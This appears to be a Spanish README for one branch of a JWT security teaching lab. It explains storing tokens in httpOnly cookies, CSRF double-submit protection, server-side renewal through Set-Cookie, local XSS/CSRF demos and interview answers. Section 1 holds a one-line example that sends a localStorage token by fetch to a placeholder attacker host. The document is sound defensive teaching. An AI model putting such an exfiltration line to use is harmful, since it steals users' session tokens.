# Rama 06-cookies-httponly · Tokens en cookies httpOnly, XSS, CSRF y renovación por Set-Cookie

> **Objetivo de la rama:** que el JavaScript de la página, incluido uno inyectado por un atacante, **no pueda leer**
> los tokens. Pagamos el precio de manejar CSRF, y el servidor pasa a renovar la sesión con `Set-Cookie`.

---

## 1. El problema que resuelve

Desde la rama 00 los dos tokens viven en `localStorage`. Cualquier script que corra en la página puede hacer esto:

```js
fetch('https://atacante.example/robo', { method: 'POST', body: localStorage.getItem('jwt-lab.session') })
```

Eso es un **XSS** (*cross-site scripting*): un comentario sin escapar, una dependencia npm comprometida, una
extensión del navegador. Con un solo `fetch` el atacante se lleva el access token **y el refresh token**, y los usa
desde su máquina durante días. La rotación (rama 02) detecta el robo, pero solo **después** de que el dueño vuelve a
refrescar.

La cookie con el atributo **`httpOnly`** existe justamente para esto: el navegador la manda al servidor en cada
request que corresponda, pero `document.cookie` no la muestra. Ningún JavaScript puede leerla.

Mover los tokens a cookies trae dos consecuencias:

1. **CSRF** (*cross-site request forgery*). El navegador adjunta las cookies **solo**, también cuando la request la
   dispara otra página. Un formulario en `sitio-malo.example` que hace `POST` a tu API llega con tus cookies.
   `localStorage` no tenía este problema, porque el token había que ponerlo a mano en un header.
2. **El front ya no puede renovar los tokens por su cuenta**, porque no los ve. Los renueva el **servidor**, con
   `Set-Cookie`.

## 2. Cómo funciona (recorrido por el código)

### Las tres cookies

| Cookie | `httpOnly` | `Path` | `Max-Age` | Para qué |
|---|---|---|---|---|
| `access_token` | ✅ | `/api` | TTL del access (60 s) | El JWT. Viaja a toda la API. |
| `refresh_token` | ✅ | `/api/auth` | Vida de la sesión (7 d) | Solo viaja a `/api/auth/*`: no se expone en cada request. |
| `csrf_token` | ❌ (a propósito) | `/` | Vida de la sesión | Valor aleatorio que el front copia en el header `X-CSRF-Token`. |

Las tres llevan `SameSite=Strict` y, en producción, `Secure` (solo HTTPS; en el laboratorio va en `false` porque
todo es `http://localhost`: ver `COOKIE_SECURE` en `config.ts`).

### Backend (NestJS)

| Archivo | Capa Nest | Qué aporta al concepto |
|---|---|---|
| `apps/api/src/app.setup.ts` | bootstrap | `cookie-parser`, el middleware que la documentación de Nest recomienda para Express: llena `request.cookies`. |
| `apps/api/src/auth/auth-cookies.ts` | utilidad HTTP | **Dónde se definen los atributos** de cada cookie, y cómo se borran (repitiendo el mismo `Path`). |
| `apps/api/src/auth/auth.controller.ts` | controller | Decide el **transporte**: cookies para el navegador, body para clientes nativos. Usa `@Res({ passthrough: true })`. |
| `apps/api/src/auth/access-token.guard.ts` | guard | Lee el token de la cookie o, si no hay, del header `Authorization: Bearer`. |
| `apps/api/src/auth/csrf.guard.ts` | guard **global** | Double-submit: si un `POST`/`PUT`/`PATCH`/`DELETE` trae cookies de sesión, exige `X-CSRF-Token` igual a la cookie `csrf_token`. |
| `apps/api/src/app.module.ts` | module | Registra `CsrfGuard` con `APP_GUARD`. |

Seis detalles que vale la pena mirar:

1. **`@Res({ passthrough: true })`.** En Nest, si inyectas el objeto `Response` de Express, por defecto **tú** te
   haces cargo de responder (`res.json(...)`) y Nest deja de serializar lo que devuelves. Con `passthrough: true`
   puedes usar `res.cookie(...)` y seguir devolviendo un objeto. Es la forma idiomática de poner cookies en Nest.
2. **La regla del canal.** Los tokens nuevos salen por el **mismo canal** por el que entró la credencial. Si el
   refresh token llegó en una cookie, la respuesta va en cookies aunque el cliente pida `X-Token-Transport: body`.
   Sin esta regla, un XSS podría llamar a `/auth/refresh` (el navegador adjunta la cookie solo) y leer el refresh token
   nuevo del body: todo lo que ganamos con `httpOnly` se perdería. Un test lo comprueba.
3. **Clientes nativos.** Una app móvil o un script no tienen "navegador" que guarde cookies. Piden los tokens en el
   body con `X-Token-Transport: body` en el login y siguen usando `Authorization: Bearer` y el refresh token en el
   body, como en las ramas 00–05. Es lo que hacen los tests de esas ramas, que siguen pasando sin cambios de fondo.
4. **CSRF solo donde hace falta.** El guard exige el header solo si la request **trae cookies de sesión**. Un cliente
   con `Bearer` no es atacable por CSRF: ningún sitio ajeno puede hacer que el navegador agregue un header
   `Authorization`. El login tiene `@SkipCsrf()`: todavía no hay sesión que aprovechar (ver "login CSRF" en los
   trade-offs).
5. **El servidor renueva la sesión.** `POST /auth/refresh` sin body: el navegador manda la cookie `refresh_token`
   (`Path=/api/auth`), el servidor rota (rama 02) y responde con tres `Set-Cookie` nuevos, incluido un `csrf_token`
   nuevo. Si el refresh falla (revocado, reutilizado, vencido), responde también con `Set-Cookie` que **borran** las
   cookies, para que el navegador no siga mandando basura.
6. **El guard CSRF es global** a propósito. En las otras ramas los guards se declaran en cada controller para que se
   vea qué protege cada ruta. Con CSRF el riesgo es el contrario: una ruta nueva que olvida la protección queda
   abierta. Global = protegido por defecto.

### Frontend (React)

| Archivo | Capa React | Qué aporta al concepto |
|---|---|---|
| `apps/web/src/auth/session.ts` | estado global | **Ya no guarda tokens.** Solo metadatos para la UI: claims, vencimientos, rotaciones. |
| `apps/web/src/api/client.ts` | infraestructura | Sin header `Authorization`. Agrega `X-CSRF-Token` (leído de la cookie `csrf_token`) en lo que no es `GET`. El refresh no lleva body. |
| `apps/web/src/lib/cookies.ts` | utilidad | `readCookie()`: solo puede leer `csrf_token`; las otras dos no aparecen en `document.cookie`. |
| `apps/web/src/components/token-lab/XssLab.tsx` | componente | Lo que un script inyectado **puede** y **no puede** hacer, y un `POST` sin header CSRF. |
| `apps/web/src/components/token-lab/RefreshTokenCard.tsx` | componente | Muestra que el refresh token existe pero es invisible. |

Tres cambios del front que conviene entender:

- **Los claims los manda el servidor.** El body del login y del refresh trae `claims`, `accessExpiresAt` y
  `refreshExpiresAt`. No son secretos (cualquiera que tenga un JWT puede decodificarlo), y la UI los necesita para el
  Token Lab. Por eso desaparecieron el inspector del JWT crudo y los simuladores de robo de las ramas 02 y 05: ya no
  hay token que el JavaScript pueda copiar. Esas lecciones siguen en sus ramas, y la lógica del servidor (rotación,
  denylist) sigue activa y probada.
- **`NO_TOKEN` también se refresca.** La cookie `access_token` tiene `Max-Age` igual al TTL. Al vencer, el navegador
  la borra y el servidor ya no la recibe: responde `NO_TOKEN`, no `TOKEN_EXPIRED`. Si el front cree tener sesión,
  intenta refrescar con la cookie de refresh, que sigue ahí aunque no la vea.
- **El lock entre pestañas sigue haciendo falta**, y ahora más: todas las pestañas comparten las **mismas** cookies.
  Si dos refrescan a la vez con el mismo refresh token, el servidor ve una reutilización y revoca la familia (rama
  02). Como el front no puede comparar refresh tokens, usa `csrf_token` como testigo: cambia en cada refresh. Si
  cambió mientras esperaba el lock, otra pestaña ya refrescó.

## 3. Diagrama de secuencia

```mermaid
sequenceDiagram
    autonumber
    participant B as Navegador (Token Lab)
    participant JS as JavaScript de la página
    participant A as NestJS API
    participant E as Sitio ajeno

    B->>A: POST /auth/login { email, password }
    A-->>B: 200 { claims, vencimientos }<br/>Set-Cookie: access_token (httpOnly)<br/>Set-Cookie: refresh_token (httpOnly, Path=/api/auth)<br/>Set-Cookie: csrf_token (legible)

    JS->>JS: document.cookie → solo "csrf_token=…"
    Note over JS: Un XSS no puede leer los tokens

    B->>A: GET /lab/ping (Cookie: access_token)
    A-->>B: 200

    Note over B: 60 s después el navegador descarta access_token
    B->>A: GET /lab/ping (sin cookie de access)
    A-->>B: 401 NO_TOKEN
    B->>A: POST /auth/refresh<br/>Cookie: refresh_token · X-CSRF-Token
    A->>A: rotar (rama 02)
    A-->>B: 200 Set-Cookie × 3 (access, refresh y csrf nuevos)
    B->>A: GET /lab/ping (reintento, cookie nueva)
    A-->>B: 200

    E->>A: POST /auth/logout-all (formulario)
    Note over E,A: Otro sitio: SameSite=Strict → sin cookies → 401<br/>Mismo sitio, otro puerto: con cookies, sin header → 403 CSRF_INVALID
```

## 4. Trade-off: qué gana y qué cuesta

| | |
|---|---|
| ✅ **XSS no roba tokens** | El script inyectado no puede llevarse ni el access ni el refresh token para usarlos desde otra máquina. |
| ✅ **El refresh token viaja menos** | `Path=/api/auth`: solo va a los endpoints de auth, no en cada request. |
| ✅ **Logout más fuerte** | El servidor borra las cookies; el JavaScript no puede "olvidar" borrarlas ni tampoco conservarlas. |
| ❌ **XSS sigue siendo grave** | Mientras el script corre en la página, puede hacer requests **como tú**: el navegador adjunta las cookies. Puede incluso leer `csrf_token` y mandar el header. `httpOnly` limita el daño a la duración de la visita; no reemplaza prevenir XSS (escapar salida, CSP, revisar dependencias). |
| ❌ **CSRF** | Hay que defenderse: `SameSite` y un token CSRF. Con `localStorage` no existía este problema. |
| ❌ **Complejidad** | Atributos de cookie que hay que acertar (`Path`, `SameSite`, `Secure`, dominio), dos transportes (cookie y body), un guard global más. |
| ❌ **Dominios** | Las cookies se atan al dominio. Si el front y la API están en dominios distintos, hace falta CORS con `credentials` y, probablemente, `SameSite=None; Secure`, que debilita la defensa CSRF. Aquí el proxy de Vite pone todo en el mismo origen. |
| ➖ **Consultas por request** | Sin cambios: mismo guard que la rama 05. |

### Las dos capas contra CSRF

| Capa | Qué hace | Cuándo no alcanza |
|---|---|---|
| `SameSite=Strict` | El navegador no manda la cookie si la request la inicia **otro sitio** | "Sitio" = esquema + dominio registrable, **sin puerto**. `localhost:8080` es el mismo sitio que `localhost:5173`. También un subdominio comprometido (`blog.tuempresa.com` frente a `app.tuempresa.com`) es el mismo sitio. Y `Strict` tiene un costo de UX: al llegar desde un enlace externo, la primera navegación no lleva cookies. |
| Token CSRF (double-submit) | Exige un header que solo puede fabricar quien lee la cookie `csrf_token`, es decir, tu propio origen | Un XSS en tu origen sí puede leerla. Y en la variante simple, un subdominio que pueda **escribir** cookies podría fijar una `csrf_token` conocida. La variante robusta la firma con HMAC atada a la sesión. |

En producción se suele usar `SameSite=Lax` (permite la navegación desde enlaces externos) más un token CSRF. Este
laboratorio usa `Strict` para que la demostración sea más clara.

### ¿Y si el guard renovara solo, sin `POST /auth/refresh`?

Una variante popular: si el access token venció pero hay cookie de refresh, el **guard** rota en la misma request y
responde con `Set-Cookie`. El front ni se entera. No lo hicimos por una razón que ya conoces: cinco requests en
paralelo llegarían con el **mismo** refresh token, la primera lo rotaría y las otras cuatro dispararían la
detección de reutilización (rama 02), que revoca la familia entera. Hacerlo bien exige un período de gracia (aceptar
el token recién rotado durante unos segundos) o un lock por familia. Un endpoint explícito con single-flight en el
front es más simple de razonar.

### Decisiones de esta rama

| Decisión | Alternativa | Por qué |
|---|---|---|
| Cookies para navegador + body para clientes nativos | Solo cookies | Una API real suele tener ambos clientes. Además, los tests de 00–05 siguen describiendo su lección. |
| La regla del canal en `/auth/refresh` | Responder siempre en el canal que se pida | Si no, un XSS obtiene el refresh token con un `fetch`. |
| Double-submit cookie simple | Token sincronizado en el servidor; double-submit firmado | El servidor no guarda nada y se entiende en un archivo. La variante firmada (HMAC del id de sesión) es la recomendación de OWASP para producción. |
| `SameSite=Strict` | `Lax` | La demostración es más nítida. `Lax` es el equilibrio habitual en producción. |
| `Max-Age` del access = TTL | Que la cookie viva lo mismo que la sesión | El navegador no guarda un JWT vencido. El costo: el servidor ve `NO_TOKEN` en vez de `TOKEN_EXPIRED`, y el front lo trata como refrescable. |
| `cookie-parser` | Parsear el header `Cookie` a mano | Es lo que recomienda la documentación de Nest para Express. |
| Sin prefijo `__Host-` | `__Host-access_token` | `__Host-` obliga a `Secure` y `Path=/`, y aquí no hay HTTPS y el refresh usa otro `Path`. En producción, `__Host-` evita que un subdominio sobrescriba la cookie: vale la pena para `csrf_token` y `access_token`. |

## 5. Escenario paso a paso en el Token Lab

Requisitos: `npm install` o `npm ci` (hay una dependencia nueva, `cookie-parser`), `npm run db:reset` y
`npm run dev`. Abre http://localhost:5173.

**A. Qué ve el navegador**

1. **Entra como operador.**
2. Abre DevTools → **Application → Cookies → http://localhost:5173**. La columna *HttpOnly* marca `access_token` y
   `refresh_token`, y la columna *Path* muestra a dónde viaja cada una. Si `refresh_token` no aparece en la lista, es
   por su `Path=/api/auth`: búscala en **Network**, en los `Set-Cookie` de la respuesta del login.
3. En la consola de DevTools escribe `document.cookie`: solo aparece `csrf_token`.
4. DevTools → **Network** → cualquier request a `/api/lab/ping`: no lleva header `Authorization`, lleva `Cookie`.

**B. Laboratorio XSS / CSRF**

1. **1. Leer lo que un script inyectado puede robar** → solo `csrf_token` y los metadatos de `localStorage` (claims y
   fechas). En la rama 05 este mismo botón habría mostrado los dos tokens.
2. **2. Usar la sesión desde el script** → `200 ATACANTE GET /auth/me`. El script no se llevó nada, pero mientras
   está en la página actúa como tú.
3. **3. POST sin header CSRF** → `403 ATACANTE CSRF_INVALID`. Las cookies llegaron, el header no.

**C. El servidor renueva con Set-Cookie**

1. Con DevTools → Network abierto, pulsa **Refrescar ahora**.
2. La respuesta de `POST /auth/refresh` no tiene tokens en el body y trae tres `Set-Cookie`. En *Application →
   Cookies*, los valores cambiaron, `csrf_token` incluido.
3. Espera a que la cuenta regresiva llegue a cero y pulsa **GET /lab/ping**: `401 NO_TOKEN` → `REFRESH` → `RETRY`.
   El `NO_TOKEN` (y no `TOKEN_EXPIRED`) es porque el navegador ya no manda una cookie vencida.

**D. CSRF desde otro sitio**

1. Con la sesión abierta, en otra terminal:

   ```bash
   node docs/06-cookies-httponly/serve-csrf-demo.mjs
   ```

2. Abre **http://127.0.0.1:8080** y pulsa **Reclamar premio**. Respuesta: `401 NO_TOKEN`. Para el navegador,
   `127.0.0.1` y `localhost` son sitios distintos: con `SameSite=Strict` no mandó las cookies.
3. Abre **http://localhost:8080** y pulsa el mismo botón. Respuesta: `403 CSRF_INVALID`. Ahora es el **mismo sitio**
   (el puerto no cuenta), así que las cookies sí viajaron, pero la página no pudo leer `csrf_token` para mandar el
   header.
4. Vuelve al Token Lab y pulsa **GET /lab/ping**: tu sesión sigue viva. Ninguno de los dos intentos ejecutó el
   logout.

**E. Dos pestañas**

1. Abre una segunda pestaña en http://localhost:5173: ya estás dentro (las cookies son compartidas).
2. Pulsa **limpiar** en el log de ambas pestañas.
3. Espera a que el access token venza y pulsa **3 en paralelo** en las dos pestañas casi a la vez. Una pestaña hace el
   `REFRESH`; la otra registra *Otra pestaña ya refrescó* y reintenta con las cookies nuevas. Ninguna recibe
   `REFRESH_REUSED`.

**F. Desde la terminal (cliente nativo)**

```bash
curl -s -X POST http://localhost:3000/api/auth/login -H 'content-type: application/json' -H 'X-Token-Transport: body' -d '{"email":"operador@lab.dev","password":"operador123"}'
```

Sin el header `X-Token-Transport`, la misma llamada responde sin tokens en el body y con `Set-Cookie`:

```bash
curl -si -X POST http://localhost:3000/api/auth/login -H 'content-type: application/json' -d '{"email":"operador@lab.dev","password":"operador123"}'
```

Los tests `apps/api/test/06-cookies-httponly.e2e-spec.ts` automatizan los escenarios del servidor (`npm test`).
Comprobé que fallan si se desactiva el guard CSRF, si la cookie del access token pierde `httpOnly` o si
`/auth/refresh` con cookie devuelve los tokens en el body.

## 6. Preguntas de entrevista

1. ¿Dónde guardarías los tokens en una SPA: `localStorage`, memoria o cookie `httpOnly`? ¿Qué te protege cada opción y
   qué no?
2. Pasaste los tokens a cookies `httpOnly` con `SameSite=Strict`. ¿Necesitas además un token CSRF?
3. Tu SPA está en `app.ejemplo.com` y la API en `api.otrodominio.com`. ¿Qué cambia con las cookies?

---

### Respuestas

**1.** `localStorage`: sobrevive a recargas y es simple, pero cualquier script de la página lo lee; un XSS se lleva
los tokens y los usa desde fuera. **Memoria** (una variable de JavaScript): un XSS tiene más difícil leerla (no hay
una API global), pero sigue siendo el mismo contexto de ejecución, y al recargar se pierde, así que hay que guardar
el refresh token en otro lado (normalmente una cookie `httpOnly`). **Cookie `httpOnly`**: ningún script la lee, así
que no se puede exfiltrar; a cambio, el navegador la manda sola y aparece CSRF, que hay que mitigar con `SameSite` y
un token CSRF. Lo habitual hoy: refresh token en cookie `httpOnly` + `Secure` + `SameSite`, con `Path` acotado, y el
access token en cookie también o en memoria. Lo importante: ninguna opción protege contra lo que un XSS hace
**mientras** está en la página. Por eso se previene el XSS en sí (escapar salida, Content-Security-Policy, cuidar las
dependencias) y se acota el daño con tokens cortos y revocables.

**2.** `SameSite=Strict` frena la mayoría de los CSRF, pero no todos: "sitio" ignora el puerto y abarca los
subdominios, así que un subdominio vulnerable o un servicio en otro puerto del mismo dominio cuentan como "mismo
sitio". También hay navegadores viejos que no respetan `SameSite`, y si alguna vez se pasa a `Lax` (lo habitual por
UX), los `GET` de navegación vuelven a llevar cookies; si algún `GET` modifica estado, queda expuesto. Por eso se
recomienda defensa en profundidad: `SameSite` + token CSRF (double-submit firmado o sincronizado) + no modificar
estado con `GET`. Una alternativa ligera es exigir un header propio en todo lo que no sea `GET`, porque un sitio
ajeno no puede agregarlo sin un preflight de CORS que tu API rechazaría.

**3.** Son sitios distintos, así que cada request de la SPA a la API es *cross-site*. Las cookies de la API solo
viajan con `SameSite=None; Secure` y con un `fetch(..., { credentials: 'include' })`, y la API debe responder CORS
con `Access-Control-Allow-Origin: https://app.ejemplo.com` (nunca `*`) y `Access-Control-Allow-Credentials: true`.
Con `SameSite=None` se pierde la primera capa contra CSRF, así que el token CSRF pasa a ser imprescindible. Además,
algunos navegadores bloquean las cookies de terceros por privacidad, lo que puede romper la sesión. Las soluciones
habituales: poner la API bajo el mismo sitio (`api.ejemplo.com`, que es same-site con `app.ejemplo.com`), un proxy
inverso que sirva `/api` desde el mismo origen (como hace aquí Vite), o el patrón **BFF** (*Backend for Frontend*): un
servidor propio de la SPA guarda los tokens del lado del servidor y el navegador solo tiene una cookie de sesión de
ese BFF.
